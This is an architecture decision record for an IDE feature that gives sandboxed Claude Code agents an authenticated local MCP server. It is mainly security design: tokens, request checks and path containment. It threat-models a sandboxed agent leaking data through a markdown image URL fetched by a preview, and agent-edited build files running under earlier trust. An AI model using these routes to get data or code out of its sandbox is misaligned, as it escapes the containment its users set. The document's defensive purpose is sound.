# 0220. Thoreau MCP: an MCP server per project window for the agents of Docker Sandbox sessions

- Status: accepted; amends [0010](0010-docker-sandbox.md) and [0204](0204-ask-claude.md); amended by
  [0221](0221-native-os-notifications.md) (OS notifications posted by Thoreau itself, no `osascript`; a click leads
  to the session)
- Date: 2026-12-29

## Context
Agents that Thoreau starts in Docker Sandbox sessions ([ADR 0010](0010-docker-sandbox.md)), Claude Code above all, work
in a terminal tab and cannot reach the IDE: they cannot show the user a file at a line, hand over generated text as a
scratch, or say that they need the user's attention. Ask Claude ([ADR 0204](0204-ask-claude.md)) goes only one way, from
the editor into the session's input. The Model Context Protocol (MCP) is how Claude Code calls tools of other programs,
and it can reach an HTTP server on the host: inside a sandbox through the sbx proxy as
`host.docker.internal:<port>`, which the proxy forwards to the host's `localhost` once a network rule allows the port.

A spike (S0, 2026-12-29) ran real Claude Code 2.1.358 against a stub server; its recordings and fake contracts are in
`modules/mcp/src/test/resources/claude-code-mcp/` (README.md there). It measured:
- Claude Code speaks revision 2026-07-28 by default since 2.1.274: it starts with `server/discover`, sends
  `tools/list` and `tools/call` as single, stateless POSTs with the headers `MCP-Protocol-Version`, `Mcp-Method` and
  (on `tools/call`) `Mcp-Name`, in lower case, and the protocol version again in each request's `_meta`
  (`io.modelcontextprotocol/protocolVersion`, namespaced keys, plus keys no revision defines). Ids are strings or
  integers, 0 included. It never sends `Origin`, `initialize` (after a good discover), notifications, GET or DELETE.
- The discover result must advertise `capabilities.tools` without `listChanged` (with it Claude opens a
  `subscriptions/listen` stream; with `capabilities: {}` it lists no tools). A bad `resultType` on `tools/list` drops
  all tools; missing `resultType`, `ttlMs` and `cacheScope` are filled in.
- A 401 is shown to the user with its body appended, and after it the server needs re-authentication for the rest of
  the session; a restarted server on the same port that knows the token is used again without a new discover.
- **The server must be up before `claude` starts:** Claude tries at 0, +0.5, +2 and +6 s and then gives up for the
  session.
- `isError` results and JSON-RPC errors reach the agent the same way, as bare text.

## Decision
### Route and server
- Direct route over HTTP: the session's Claude Code calls Thoreau's server itself. **One server per project window**,
  bound to `127.0.0.1` (explicitly, not the JDK's loopback address, which is `::1` when IPv6 is preferred; as
  [ADR 0018](0018-html-preview-server.md)), `POST /mcp` only.
- Hand-written on the JDK's `com.sun.net.httpserver` with Jackson 3, like the preview server (ADR 0018): no MCP SDK, no
  Ktor. Module `modules/mcp`, package `dev.sluide.mcp`: `McpServer` (the thin HTTP layer), `McpProtocol` (the
  protocol, testable without HTTP), `McpTokens`, `McpTool` with `McpToolResult`, `McpSessionId`.
- Every request runs on a virtual thread of its own, where the tools run and may block. The executor is a raw
  `Executors.newVirtualThreadPerTaskExecutor()`, as the preview server's (ADR 0060 lists it as a raw executor that stays):
  the server catches every throwable of answering a request, Errors included (a tool's `TODO()`, a stack
  overflow), logs it at ERROR with its stack trace and answers 500. It does not rethrow: the client gets an answer, the
  failure is logged once, and the request's virtual thread ends anyway. So the module needs no `background-tasks` and
  no JavaFX.
- `start()` throws `BindException` when the port is taken (the caller picks another); `stop()` stops at once (no grace
  period) and interrupts the tools of requests in flight; the server can be started again after it stopped.

### Protocol: revision 2026-07-28 only
- The user's choice, and Claude Code's default since 2.1.274. No `initialize` handshake.
- Stateless Streamable HTTP with JSON responses only (no SSE). Other methods than POST get 405 (`Allow: POST`), other
  paths 404.
- Methods: `server/discover`, `tools/list`, `tools/call`; the revision has no `ping`. A notification (no id) is checked
  like a request and then accepted with 202 and no body.
- Discover answers exactly `resultType: "complete"`, `supportedVersions: ["2026-07-28"]`, `capabilities: {tools: {}}`,
  `_meta: {"io.modelcontextprotocol/serverInfo": {name: "thoreau", version}}` (the jar's `Implementation-Version`, else
  `dev`), `instructions` (at most 4,096 characters), `ttlMs: 0`, `cacheScope: "private"`. `tools/list` answers the
  tools with `resultType`, `ttlMs` and `cacheScope`, without pagination; `tools/call` answers
  `{resultType, content: [{type: "text", text}], isError}`.
- A batch (a JSON array) is an invalid request (-32600): the revision's `JSONRPCMessage` is one request, notification
  or response.
- An unknown tool is a JSON-RPC error -32602 (HTTP 200). A tool that throws an exception (unchecked or checked, an
  `IOException` too) is an `isError` result with a generic text, and the log names the tool and the exception, never
  the arguments; a tool's exception messages must not quote argument values either. A tool is interrupted only when the
  server stops, which has closed the connection already: no result reaches the agent, an INFO line names the tool,
  and its thread keeps the interrupt.
  An Error thrown by a tool is no tool result: the server answers 500, as above.

### Security
Checks per request, in this order (after the path and the method):
1. any `Origin` header, even an empty one and even with a valid token → 403;
2. `Authorization: Bearer <token>` (the scheme in any case) missing, unknown or revoked → 401 with
   `WWW-Authenticate: Bearer` and a generic body that never echoes the token ("Unauthorized: this session's Thoreau MCP
   token is not valid. Restart the session in Thoreau.", code -32001 as in the recordings);
3. a body over 2 MiB → 413: at most 2 MiB and one byte are read, whatever `Content-Length` says or a chunked body
   does not say; a body that is not one JSON value → 400 -32700; no JSON-RPC 2.0 request → 400 -32600;
4. `initialize`, a missing protocol version, or one other than 2026-07-28 (the `MCP-Protocol-Version` header, else
   the `_meta` one) → 400 -32022 with `data: {supported: ["2026-07-28"], requested}` (`initialize`'s requested is
   its `params.protocolVersion`), so a legacy client fails clearly instead of half-working;
5. a protocol header missing or not matching the body → 400 -32020: `MCP-Protocol-Version` ≠ the `_meta` version,
   `Mcp-Method` ≠ `method`, on `tools/call` `Mcp-Name` ≠ `params.name`;
6. an unknown method → 404 -32601.

- `Host` is not checked: requests arrive through the sbx proxy as `host.docker.internal:<port>`. The token in a
  header takes the place of ADR 0018's token in the path.
- **Tokens:** random 256 bits, URL-safe Base64, in memory only, exactly one per session (minting again replaces it).
  They are kept as SHA-256 hashes and looked up by the hash of what was sent: the time a lookup takes depends on the
  hash of what was sent, which tells nothing about a valid token.
- **Rate limit:** at most 20 `tools/call` per 10 s per session, as a sliding window of the calls that passed; a call
  over it is an `isError` result "Too many calls; wait a few seconds." (HTTP 200) and does not run the tool.
- **Logs:** start and stop with the address, and one line per request with the method (only if it is one of the
  three, else "other method"), the status and the duration. Never bodies, headers or tokens (`docs/safety.md`,
  "Secrets").

### Ports and settings
- **Range:** 28700–28799, below the ephemeral ports of Linux (32768 and up) and macOS (49152 and up), so that no
  outgoing connection takes a project's port by chance. A user may choose any port from 1024 to 65535.
- **Picking** (`McpPorts.pick`): the first port of the range that no other remembered project stores and that can be
  bound on `127.0.0.1` now.
- **Storage:** the `mcp` field of the project data (ADR 0090), e.g. `{"port": 28712, "enabled": false}`; `enabled` is
  written only when false (MCP is on by default), unknown fields are kept, unusable values count as the defaults. Plain
  text and no secret: a token is never stored.
- **Window bean** `ThoreauMcp` (ADR 0014) owns the server, the tokens and the sessions' tabs. `prepareSession(folder)`
  runs on the FX thread right before a session's terminal starts and **binds before it returns**: the spike showed that
  Claude Code gives up after about 6 s for the whole session if the server is not listening when it starts. Reading the
  projects for the taken ports (tens of small files) and one bind are quick enough for the FX thread. The server starts
  with the first session, serves the later ones and stops when the window closes. It returns `null` when MCP is off or
  no port can be bound; the session then starts without MCP, and the reason is logged once and shown on the page.
- **Re-pick:** when the stored port cannot be bound, the first port of the range that can be, that no other project
  stores and that has not just failed is picked (it may be lower than the stored one), stored and logged; the port in
  a session's config is the one bound at its `prepareSession`.
- **Tokens per session:** `prepareSession` mints one for a new `McpSessionId` and puts it into the grant's
  `--mcp-config` JSON (`http://host.docker.internal:<port>/mcp`, `Authorization: Bearer …`); `end(session)` revokes
  it. Tokens are in memory only and the grant has no `toString` that would show one.
- **Project Settings → Thoreau MCP** (`McpProjectSettingsPage`): the switch, the port (empty: picked automatically), the
  server's state and a note. An invalid port stores nothing and keeps the dialog open; unchanged values write nothing.
  A port the user did not change stays as stored, which a session may have picked while the dialog was open.
  After a change, `settingsChanged(folder)` stops the server only when MCP is now off or the stored port (also none)
  differs from the one it listens on, and only stopping it revokes every token: running sessions then lose the
  connection (refused while no server listens, 401 once one is on their port again), and the next session starts it
  again. Any other change keeps the server and the tokens.

### Tools
`open_file(path, line?, column?, endLine?, endColumn?)`, `create_scratch(name, extension, content)` and
`notify(message)` (package `dev.sluide.mcp.tools`, free of JavaFX). The server's `instructions` say when to use them.
A tool's description says what it does and when to use it, never how Thoreau shows the result (the user's decision).
They call `McpActions` on the request thread; `ide` (`WindowMcp`) does the window's part on the FX thread and waits at
most 10 s, after which the agent reads "Thoreau did not respond in time." and work that has not started is dropped.
The FX thread never waits on the server.

- **Where things show:** on the side of the editor area away from the calling session's tab, on the right when that tab
  is gone or not yet bound. A file that is open already is selected where it is.
- **Never takes the focus.** An agent's opens are the app's own: no focus change, no change of the side the keyboard
  acts on, nothing in Back and Forward. What the side holding the focus shows never changes: a file that would open
  there opens on the other side, and an open one that the side does not show moves over
  ([editor-tabs.md](../features/editor-tabs.md), `EditorArea.openFileOnSide`).
- *Added 2026-12-30:* **An agent's opens show the source only.** Markdown and HTML previews load remote images and
  resources on open, an exception decided for files the user opens ([ADR 0016](0016-markdown-preview.md), 0017, 0018).
  Through MCP an agent could write `![](https://host/?data=…)` and have the host fetch it, past the sandbox's network
  policy. So `open_file` and `create_scratch` open a file that is not open yet source-only (`openFileOnSide(…,
  sourceOnly = true)`, `FileViewer.openSourceOnly`): a preview starts in Source and renders nothing, not even off
  screen, until the user switches to Split or Preview or exports it, which is then the user's decision. A compose file,
  whose view runs `docker compose config` on open whatever side it shows (it follows remote `include:` entries), opens
  as plain text. A file that is open already keeps its view and mode, the user's choice; a source-only tab whose file
  is renamed opens source-only again. Images, EPUB, PDF and media load nothing remote and open as usual; encrypted
  files show nothing until the user unlocks them, and then open as usual.
- **Known limit: trust-gated runs on open still start.** Source-only covers what a view loads, not what a trusted
  project runs when a file opens: in a trusted project, an agent's open of a build file loads Gradle's task list
  (running the build scripts, maybe downloading the wrapper's distribution, ADR 0085), a `Cargo.toml` runs `cargo
  metadata`, and a `.rs` or `.java` file starts rust-analyzer or jdtls, which may run build scripts, download crates
  or import the Gradle build (ADR 0215, 0179). Trust is not asked again for changes made outside Thoreau, so what the
  agent changed in the sandbox runs under the trust given before. The user decided to document this, not to change it.
- **open_file** takes a path relative to the project or absolute (the sandbox mounts the project at the same path).
  Lines and columns are 1-based (columns in UTF-16 units) and clamped to the text; with an end the range is selected.
  A path whose normalized form is outside the project folder (under its own or its real spelling) is refused before
  any file system lookup, so that the answer tells nothing about files elsewhere and contacts no automounted host; an
  outside alias of the project is refused with it. The checked path's real path must then lie inside the folder's real
  path and be a regular file. `..` is applied to the path as written, before any link is followed. A link that cannot
  be followed gets the same answer as one that leads out.
- **create_scratch** removes invisible and reordering characters, line breaks and tabs from the name and refuses
  blank names, `.`, `..` and path separators; `ide` then applies `safeBaseName` (the characters no file name takes, at
  most 60 code points). The extension is 1 to 16 letters and digits, the content at most 1 MiB. The file is written on
  the request thread into the `from-agents` folder of the scratches folder, which keeps what agents made apart from
  the user's scratches; a taken name gets a number (`ScratchFiles.create` with `CREATE_NEW`, so two sessions never
  overwrite each other). It is opened as above, and the agent reads its bare name, never its folder. A call that
  times out after the file was written leaves the file, so a retry gets the next number (`name_1`).
  - The explorer does not reveal it: its selection would move under the user, who may be about to act on it. The file
    shows in its tab and under Scratches → `from-agents`, and Select Opened File exists.
- **notify** removes invisible and reordering characters, empties blank lines, keeps at most one in a row and cuts
  after 500 characters. In the window it marks the session's tab (`EditorArea.markForAttention`) and shows the message
  in a **notice row** under the trust bar: the tab's name ("Docker Sandbox" without a tab), the message in one
  paragraph of at most three lines (all of it in the tooltip), **Show** (selects the session's tab, the user's action;
  gone once that tab is closed) and a button that hides the row. The latest message replaces the shown one. When the
  window is not focused, an **OS notification** "Thoreau: <tab name>" is sent too, off the FX thread, never through
  a shell:
  - macOS: posted by Thoreau itself through `UNUserNotificationCenter` ([ADR 0221](0221-native-os-notifications.md),
    which replaced `osascript`);
  - Linux: `notify-send --app-name=Thoreau`, from libnotify 0.7.10 on with `--action=default=Show --wait` so that a
    click is seen, otherwise the plain command (5 s timeout) ([ADR 0221](0221-native-os-notifications.md)). In the
    body `&`, `<` and `>` are escaped (it reads markup) and backslashes doubled (it unescapes them, so `\074` would be
    a `<` again; checked against notify-send 0.8.6). The title stays as it is: the summary is plain text;
  - other systems: none. A tool that cannot be started is logged once.

### Sandbox wiring
- `ide` sets `DockerSandbox.sessionSetup` ([ADR 0010](0010-docker-sandbox.md)). For a session it asks
  `ThoreauMcp.prepareSession`, and with a grant adds:
  - the prefix `sbx policy allow network localhost:<port> >/dev/null 2>&1; ` (the network rule, global as rules need no
    sandbox name then; a failing rule does not stop the session);
  - the suffix ` -- --mcp-config "$SLUIDE_MCP_CONFIG"` (the server is named `thoreau`);
  - the environment variable `SLUIDE_MCP_CONFIG` with the config JSON and the token
    ([ADR 0120](0120-private-http-environment-variables-in-terminals.md)'s pattern).
  The tab gets bound to the session when it starts, and the token is revoked when the program ends.
- Sessions whose agent takes no arguments get nothing. Claude Code sessions get MCP; Environment sessions only when
  `sbxenv.yaml` names `agent: claude` and neither `cmd` nor `entrypoint` (arguments after `--` would replace them). A
  file without an `agent` key, or one that cannot be read, gets nothing.
- **Known limit: the token is in `sbx`'s process arguments.** The shell expands the variable, so while the session
  runs a local user can see the token with `ps`. It is in neither the shown command nor the tab's tooltip nor the logs.
  Its reach is limited: opening project files, creating scratches and notifying through this window, only while the
  session runs ([ideas](../ideas/thoreau-mcp-later.md) has the way around it).

## Consequences
- Claude Code before 2.1.274, and any Claude Code run with `MCP_PROTOCOL_NEGOTIATION=legacy`, cannot connect: their
  `initialize` gets the unsupported-version error, which they show verbatim.
- Tokens live only as long as the window's server: after a revocation, a settings change or a restart of the window
  or the app, a running session loses the connection (once a server is on its port again it gets 401, and Claude marks
  the server as needing re-authentication); the session has to be restarted.
- The server has to be bound before the session's `claude` starts, so the start of a session waits for the bind.
- The spike's recordings are the fake: the tests replay them against the real server (`McpServerReplayTest`). A new
  Claude Code version is recorded again.
